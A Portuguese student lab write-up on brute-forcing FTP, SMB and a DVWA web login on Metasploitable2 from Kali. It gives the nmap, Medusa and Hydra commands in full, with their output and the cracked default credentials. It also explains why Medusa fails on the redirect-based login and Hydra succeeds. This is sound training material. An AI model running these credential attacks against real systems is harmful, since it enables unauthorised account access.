# Desafio 1 — Ataques de Força Bruta (Medusa / Hydra)
 
Laboratório de ataques de força bruta contra serviços vulneráveis, usando **Kali Linux** (atacante) e **Metasploitable2** (vítima), ambos em VirtualBox na mesma rede interna.
 
- **Atacante:** Kali Linux
- **Vítima:** Metasploitable2 — IP `192.168.15.16`
- **Ferramentas:** Nmap, Medusa, Hydra, Docker (para o DVWA)
 
---
 
## 1. Reconhecimento com Nmap
 
```bash
nmap -sV 192.168.15.16
```
 
**Resultado (trecho relevante):**
 
```
PORT     STATE SERVICE      VERSION
21/tcp   open  ftp          vsftpd 2.3.4
22/tcp   open  ssh          OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp   open  telnet       Linux telnetd
25/tcp   open  smtp         Postfix smtpd
53/tcp   open  domain       ISC BIND 9.4.2
80/tcp   open  http         Apache httpd 2.2.8 ((Ubuntu) DAV/2)
111/tcp  open  rpcbind      2 (RPC #100000)
139/tcp  open  netbios-ssn  Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn  Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
...
```
 
O scan confirmou portas abertas de **FTP (21)**, **SMB (445)** e **HTTP/DVWA (80)** — os três alvos escolhidos para os ataques de força bruta.
 
📸 `prints/nmap.png`
 
---
 
## 2. Ataque 1 — Força bruta em FTP (Medusa)
 
Primeira tentativa usando a wordlist padrão `rockyou.txt`, que não estava disponível descompactada:
 
```bash
medusa -h 192.168.15.16 -u msfadmin -P /usr/share/wordlists/rockyou.txt -M ftp
```
 
```
FATAL: Failed to open file /usr/share/wordlists/rockyou.txt - No such file or directory
```
 
Em vez de descompactar o arquivo grande de wordlist, optei por uma wordlist pequena e direcionada:
 
```bash
echo -e "123456\nmsfadmin\npassword\nadmin" > ~/senhas.txt
medusa -h 192.168.15.16 -u msfadmin -P ~/senhas.txt -M ftp
```
 
**Resultado:**
 
```
ACCOUNT CHECK: [ftp] Host: 192.168.15.16 (1 of 1, 0 complete) User: msfadmin (1 of 1, 0 complete) Password: 123456 (1 of 4 complete)
ACCOUNT CHECK: [ftp] Host: 192.168.15.16 (1 of 1, 0 complete) User: msfadmin (1 of 1, 0 complete) Password: msfadmin (2 of 4 complete)
ACCOUNT FOUND: [ftp] Host: 192.168.15.16 User: msfadmin Password: msfadmin [SUCCESS]
```
 
✅ **Credencial encontrada:** `msfadmin : msfadmin`
**Por que funcionou:** usuário e senha idênticos — uma das falhas mais comuns em ambientes de teste/legado, sem bloqueio de tentativas (lockout) configurado no FTP.
 
📸 `prints/Ataque 1.png`
 
---
 
## 3. Ataque 2 — Força bruta em SMB (Medusa)
 
Criada uma lista de usuários prováveis e reaproveitada a lista de senhas:
 
```bash
echo -e "msfadmin\nadmin\nroot\nuser" > usuarios.txt
medusa -U usuarios.txt -P senhas.txt -h 192.168.15.16 -M smbnt
```
 
**Resultado:**
 
```
ACCOUNT CHECK: [smbnt] Host: 192.168.15.16 (1 of 1, 0 complete) User: msfadmin (1 of 4, 0 complete) Password: 123456 (1 of 4 complete)
ACCOUNT FOUND: [smbnt] Host: 192.168.15.16 User: msfadmin Password: 123456 [SUCCESS (ADMIN$ - Access Allowed)]
```
 
✅ **Credencial encontrada:** `msfadmin : 123456`, com acesso administrativo ao compartilhamento `ADMIN$`
**Por que funcionou:** mesma causa raiz do ataque anterior — credenciais fracas e previsíveis, sem política de bloqueio por tentativas incorretas no serviço Samba.
 
📸 `prints/Ataque 2.png`
 
---
 
## 4. Ataque 3 — Força bruta em formulário web (DVWA)
 
### Subindo o DVWA
 
```bash
sudo apt install docker.io -y
sudo systemctl start docker
sudo docker run -d -p 8080:80 vulnerables/web-dvwa
```
 
📸 `prints/Subindo DVWA.png`
 
Login feito manualmente em `http://192.168.15.16/dvwa/` com `admin / password`, e nível de segurança (DVWA Security) ajustado para **Low**.
 
📸 `prints/DVWA pós acesso.png`
 
### Primeira tentativa — Medusa (`web-form`)
 
```bash
medusa -h 192.168.15.16 -u admin -P ~/senhas_dvwa.txt -M web-form \
  -m FORM:"dvwa/login.php" \
  -m FORM-DATA:"post?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Login failed"
```
 
**Resultado:** erro repetido em todas as tentativas (`error code 302`), mesmo com a sintaxe corrigida do módulo.
 
**Investigação:** usando `curl -v` direto contra o formulário, confirmei que o DVWA sempre responde com `HTTP/1.1 302 Found` e `Location: login.php` após o POST — tanto para senha certa quanto errada (padrão **Post-Redirect-Get**). O texto "Login failed" só aparece na página *seguinte*, depois do redirecionamento. O módulo `web-form` do Medusa (v2.1, por Luciano Bello) **não segue redirecionamentos HTTP**, então nunca consegue localizar esse texto e trata a resposta como erro genérico, em vez de sucesso/falha.
 
> **Conclusão técnica:** essa é uma limitação conhecida do módulo `web-form` do Medusa ao atacar aplicações com fluxo de login via redirecionamento (PRG), como o DVWA — não um erro de sintaxe do comando.
 
### Pivô de ferramenta — Hydra
 
Como o próprio desafio permite adaptar as ferramentas, troquei para o **Hydra**, que segue redirecionamentos HTTP nativamente:
 
```bash
hydra -l admin -P ~/senhas_dvwa.txt 192.168.15.16 http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```
 
**Resultado:**
 
```
[DATA] max 4 tasks per 1 server, overall 4 tasks, 4 login tries (l:1/p:4), ~1 try per task
[DATA] attacking http-post-form://192.168.15.16:80/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed
[80][http-post-form] host: 192.168.15.16   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
```
 
✅ **Credencial encontrada:** `admin : password`
**Por que funcionou:** credencial padrão de instalação do DVWA, nunca alterada, somada à ausência de limite de tentativas no formulário de login.
 
📸 `prints/WebForm concluido.png`
 
---
 
## 5. Resumo dos resultados
 
| # | Serviço | Ferramenta | Usuário | Senha | Observação |
|---|---------|-----------|---------|-------|------------|
| 1 | FTP (21) | Medusa | `msfadmin` | `msfadmin` | Credencial padrão |
| 2 | SMB (445) | Medusa | `msfadmin` | `123456` | Acesso admin ao `ADMIN$` |
| 3 | Web login (DVWA) | Hydra (após Medusa falhar) | `admin` | `password` | Medusa não segue redirect 302; Hydra sim |
 
## 6. O que aprendi
 
- Como reconhecer serviços e versões vulneráveis com Nmap antes de qualquer ataque.
- A sintaxe real do módulo `web-form` do Medusa é bem diferente da que aparece na maioria dos tutoriais genéricos (campos separados em `FORM`, `FORM-DATA` e `DENY-SIGNAL`, sem os placeholders `^USER^`/`^PASS^`).
- Nem toda ferramenta lida com o mesmo tipo de aplicação: o padrão Post-Redirect-Get do DVWA quebrou o Medusa, mas não o Hydra — entender *por que* uma ferramenta falha é tão importante quanto saber usá-la.
- Reforcei na prática por que senhas padrão/fracas e a ausência de bloqueio de tentativas são falhas críticas e muito comuns em ambientes reais.
 
## Ambiente
 
- Kali Linux (atacante) e Metasploitable2 (vítima) em VirtualBox, rede interna isolada.
- DVWA executado via Docker (`vulnerables/web-dvwa`) dentro do Kali.
- Wordlists pequenas e direcionadas, criadas manualmente para o teste (não foi necessário usar `rockyou.txt`).
 